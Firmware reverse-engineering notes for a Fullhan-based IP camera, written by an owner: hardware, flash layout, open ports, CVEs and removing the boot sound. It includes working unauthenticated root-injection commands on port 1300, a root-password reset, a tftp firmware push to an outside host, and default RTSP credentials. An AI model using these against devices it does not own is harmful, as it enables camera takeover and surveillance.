# Firmware notes (YGT AJL33PQ0866 / Fullhan FH8626V100)

Reverse-engineering notes for the camera itself (the Linux system inside it), separate from
the [network protocol](../decode/PROTOCOL.md) the Home Assistant integration speaks.

Everything here was found on my own camera: model `AJL33PQ0866`, firmware
`YGT.AJL33PQ0866-v230511.1400`, built 2022‑08‑04.

> ⚠️ **Security warning.** This camera ships an **unauthenticated root command channel on
> TCP 1300** (see below). Anyone on the same network can run commands on it as root, with no
> password. Keep these cameras on an isolated VLAN with no internet access. This is the public
> vulnerability **CVE‑2026‑51402**.

## Hardware / OS

| | |
|---|---|
| SoC | Fullhan **FH8626V100** (ARMv6/v7, single core) |
| Kernel | Linux **4.9.129**, built `zt@fullhan` 2022‑08‑04 |
| libc | uClibc (gcc 6.5.0) |
| RootFS | SquashFS (xz), read‑only, on `/app` |
| Writable | JFFS2 on `/app/userdata` (config) and `/app/res` (resources) |
| Userland | BusyBox v1.26.2 (ash) |
| Sensors | GC1054 / JXF37 MIPI (per model) |
| Main app | `/app/abin/apollo` (RTSP server, device logic, boot sound) |

## Flash layout (`/proc/mtd`)

```
mtd0  0x010000  bootstrap
mtd1  0x010000  uboot-env
mtd2  0x030000  uboot
mtd3  0x300000  kernel        (uImage, Linux 4.9.129)
mtd4  0x080000  data          (JFFS2, rw)  -> /app/userdata
mtd5  0x080000  res           (JFFS2, rw)  -> /app/res
mtd6  0x3b0000  app           (SquashFS, ro) -> /app
```

Kernel command line: `console=ttyS0,115200 mem=39M mtdparts=spi_flash:...`. So there is also a
**serial/UART console** on `ttyS0` @ 115200 for anyone who prefers the hardware route.

## Open TCP ports (observed on my unit, on the LAN)

| Port | Service | Notes |
|------|---------|-------|
| 23 | BusyBox telnetd | root login; password unknown, common defaults fail (CVE‑2026‑51405) |
| 1300 | vendor `<SYSTEM>` channel | **unauthenticated command execution** (CVE‑2026‑51402) |
| 843 | vendor | also answered `<SYSTEM>`‑style probes; not characterised |
| 6688 | snapshot | `http://IP:6688/snapshot.jpg` (CVE‑2026‑51404) |
| 8554 | RTSP | `rtsp://admin:admin123456@IP:8554/profile0` (main) / `profile1` (sub) |
| 16668 | vendor control | the local protocol the integration uses (needs the owner token) |

In the vendor's AP‑setup mode only 8554 is reported open; the command ports above are reachable
once the camera is on your normal Wi‑Fi.

## The port‑1300 command channel (how to get in, no password)

The service on TCP 1300 runs the body of a `<SYSTEM>…</SYSTEM>` message in a shell as **root**
and replies `<SYSTEM_ACK>ok</SYSTEM_ACK>`. It does not return the command's output (blind).

```sh
printf '<SYSTEM>id</SYSTEM>' | nc <IP> 1300      # -> <SYSTEM_ACK>ok</SYSTEM_ACK>
```

Because it is blind, there are two easy ways to actually use it:

**A. Get an interactive shell.** Set a temporary root password, then telnet in (port 23 is
already open). The password lives in RAM only, so a **reboot reverts it**:

```sh
printf '<SYSTEM>echo "root:TEMPPASS" | chpasswd</SYSTEM>' | nc <IP> 1300
telnet <IP>        # login: root / TEMPPASS
```

**B. Push files out with the camera's own `wget`/`tftp`** (the box has no `nc` outbound, but
`wget` and a `tftp` client work). This is how I dumped the firmware without writing anything:

```sh
# on a laptop: run a TFTP server (see original/README.md). Then, via port 1300:
printf '<SYSTEM>cd /tmp; tftp -p -b 1400 -l /dev/mtdblock6 -r app.bin <LAPTOP> 6969 &</SYSTEM>' | nc <IP> 1300
```

## The boot voice ("welcome to use")

The annoying power‑on announcement is `/app/res/wav/welcome.wav`. The other prompts live next
to it (`beep.wav`, `doorbell.wav`, `reset.wav`, `upgrade.wav`, `wifi_on.wav`, …). It is played
by the `apollo` binary at startup, which is why no app setting and no speaker‑volume change can
silence it (volume 0 still plays it at full level — tested).

`/app/res` is a **writable JFFS2** partition, so the fix persists across reboots and is
reversible. Rename or replace the file:

```sh
# from a root shell (method A above):
mv /app/res/wav/welcome.wav /app/res/wav/welcome.wav.off   # reversible; reboot to test
```

A factory reset or a firmware update may restore it.

## RTSP password

`admin` / `admin123456` on port 8554 for this model. It is **not** stored as plain text in the
flash — it is computed/checked inside the `apollo` binary, and differs per model. So there is no
config file to read it from; recovering it on a model where `admin123456` fails means reversing
`apollo` or using the PSIA endpoint below.

## Related public research / CVEs (2026)

Same SoC/firmware family (tested by others on model AJL30PG0803, fw v201222.1007):

- **CVE‑2026‑51402** – unauthenticated OS command injection via the `<SYSTEM>` protocol on
  TCP 1300 (what I used above).
- **CVE‑2026‑51403 / 51406** – unauthenticated PSIA API (`/PSIA/*`); `GET
  /PSIA/Security/AAA/users` reportedly returns admin credentials in plain text.
- **CVE‑2026‑51404** – unauthenticated JPEG snapshot on TCP 6688.
- **CVE‑2026‑51405** – BusyBox telnetd enabled by default.
- **CVE‑2026‑51407** – Wi‑Fi SSID/PSK stored in plain text in `/app/userdata/ifcfg.wlan0`.

Prior art for this chip family: the `pingumacpenguin/FH86XX_Cameras` project documents the same
port‑1300 `<SYSTEM>` channel and an SD‑card `iu.sh` hook on FH8616 units.

## The dumps

The seven raw partitions are in [`original/`](original/), published after redacting my own
data: the Wi‑Fi SSID/PSK (`mtd4`) and the per‑device UID `CTEI` (`mtd1`, `mtd3`) are blanked.
The vendor binaries and the camera's self‑signed TLS key (`mtd6`) are left in. See
[`original/README.md`](original/README.md) for the file list, checksums, redactions and how to
extract them.
